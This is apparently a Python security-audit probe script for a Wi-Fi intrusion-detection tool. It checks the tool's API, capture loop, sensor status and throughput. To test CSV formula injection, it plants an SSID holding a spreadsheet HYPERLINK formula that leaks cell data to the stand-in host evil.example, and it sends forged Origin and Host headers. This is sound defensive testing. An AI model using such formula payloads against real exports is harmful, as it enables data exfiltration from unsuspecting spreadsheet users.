# Sonda audytowa z 2026-11-04. Uruchamiać z katalogu repozytorium:
#   uv run python docs/audits/2026-11-04-dowody/runtime_probes.py
# Nie modyfikuje kodu aplikacji; monkeypatching tylko w obrębie procesu sondy.
"""Audit probes for API, capture loop, sensor and throughput. No application code is modified:
monkeypatching happens only on objects inside this process."""

from __future__ import annotations

import sys
import tempfile
import time
from pathlib import Path

sys.path.insert(0, str(__import__("pathlib").Path(__file__).resolve().parents[3]))

from fastapi.testclient import TestClient  # noqa: E402

from tests.builders import beacon  # noqa: E402
from wiguard.api import create_app  # noqa: E402
from wiguard.capture import ChannelHoppingCapture  # noqa: E402
from wiguard.capture.adapter import AdapterError, MonitorAdapter  # noqa: E402
from wiguard.config import WiGuardConfig  # noqa: E402
from wiguard.evaluation.synthetic import HOME, START, SimulatedAP  # noqa: E402
from wiguard.pipeline import DetectionPipeline  # noqa: E402
from wiguard.runtime import Sensor, StateReader, StateWriter  # noqa: E402

CFG = WiGuardConfig()


def header(title: str) -> None:
    print(f"\n=== {title}")


def api_probes() -> None:
    header("API: CSV formula injection and cross-site WebSocket")
    with tempfile.TemporaryDirectory() as tmp:
        db = Path(tmp) / "s.db"
        pipeline = DetectionPipeline(CFG)
        evil = '=HYPERLINK("http://evil.example/?"&A1,"x")'
        for i in range(30):
            pipeline.add_frame(beacon(i, ssid=evil))
        with StateWriter.open(db) as store:
            store.record(pipeline.evaluate(), observed_at=START, resolve_after=300)
        client = TestClient(create_app(CFG, state_path=db))
        body = client.get("/api/export/aps.csv").text.splitlines()[1]
        print(f"  aps.csv row: {body[:80]}")
        import csv, io
        cell = next(csv.reader(io.StringIO(body)))[1]
        print(f"  decoded SSID cell starts with '=' (spreadsheet formula): {cell.startswith('=')}")
        with client.websocket_connect(
            "/api/live?after_id=0", headers={"Origin": "https://evil.example"}
        ) as ws:
            print("  WebSocket from Origin https://evil.example accepted (no Origin check)")
            ws.close()
        r = client.get("/api/aps", headers={"Host": "attacker.example"})
        print(f"  GET with Host: attacker.example -> {r.status_code} (DNS-rebinding guard: none)")


def capture_busy_loop() -> None:
    header("capture: every channel fails to tune (adapter unplugged)")
    calls = {"set_channel": 0}

    def fail(self, channel):
        calls["set_channel"] += 1
        return "No such device (-19)"

    MonitorAdapter.preflight = lambda self, **_: None
    MonitorAdapter.enter_monitor = lambda self: None
    MonitorAdapter.restore_managed = lambda self: None
    MonitorAdapter.internal_connected = lambda self: True
    MonitorAdapter.set_channel = fail
    settings = CFG.capture.model_copy(update={"monitor_settle_seconds": 0})
    capture = ChannelHoppingCapture(settings)
    started = time.monotonic()
    stats = capture.run(lambda p: None, duration_seconds=1.0)
    print(f"  1 s run: {calls['set_channel']} set_channel calls (each = one `iw` process live), "
          f"{stats.failed_hops} failed hops, packets={stats.packets}; returned after "
          f"{time.monotonic() - started:.2f} s; no error raised")


def sensor_status_when_capture_never_started() -> None:
    header("sensor: preflight fails (e.g. not root) -> what does the database say?")

    def refuse(self, **_):
        raise AdapterError("monitor-mode capture must run as root")

    MonitorAdapter.preflight = refuse
    with tempfile.TemporaryDirectory() as tmp:
        db = Path(tmp) / "s.db"
        cfg = CFG.with_overrides({"runtime.state_path": db})
        try:
            Sensor(cfg).run(duration_seconds=1)
        except AdapterError as error:
            print(f"  raised: {error}")
        with StateReader.open(db) as reader:
            status = reader.status()
        print(f"  sensor_status mode={status and status.get('mode')} observed_at set="
              f"{bool(status and status.get('observed_at'))} -> API reports 'online' for ~15 s")


def throughput() -> None:
    header("throughput: parse + pipeline on synthetic beacons, and flush cost with many APs")
    packets = HOME.beacons(start=START, count=20_000)
    pipeline = DetectionPipeline(CFG)
    started = time.perf_counter()
    for p in packets:
        pipeline.process(p)
    elapsed = time.perf_counter() - started
    print(f"  process(): {len(packets) / elapsed:,.0f} beacons/s (one AP, prebuilt Scapy objects)")
    raw = [bytes(p) for p in packets[:5000]]
    from scapy.layers.dot11 import RadioTap
    started = time.perf_counter()
    for b in raw:
        RadioTap(b)
    print(f"  Scapy dissection alone: {len(raw) / (time.perf_counter() - started):,.0f} frames/s")

    for n_aps in (100, 500):
        pipeline = DetectionPipeline(CFG)
        for k in range(n_aps):
            ap = SimulatedAP(f"02:00:00:00:{k // 256:02x}:{k % 256:02x}", f"Net{k % 50}")
            for p in ap.beacons(start=START, count=300):
                pipeline.process(p)
        started = time.perf_counter()
        result = pipeline.evaluate(now=START + 31, evidence_window=300)
        evaluate_s = time.perf_counter() - started
        with tempfile.TemporaryDirectory() as tmp, StateWriter.open(Path(tmp) / "s.db") as store:
            started = time.perf_counter()
            store.record(result, observed_at=START + 31, resolve_after=300)
            first = time.perf_counter() - started
            started = time.perf_counter()
            store.record(result, observed_at=START + 36, resolve_after=300)
            second = time.perf_counter() - started
        print(f"  {n_aps} APs x 300 samples: evaluate {evaluate_s:.2f} s, record {first:.2f} s "
              f"(first) / {second:.2f} s (next); runs inside the capture callback")


if __name__ == "__main__":
    api_probes()
    throughput()
    capture_busy_loop()
    sensor_status_when_capture_never_started()
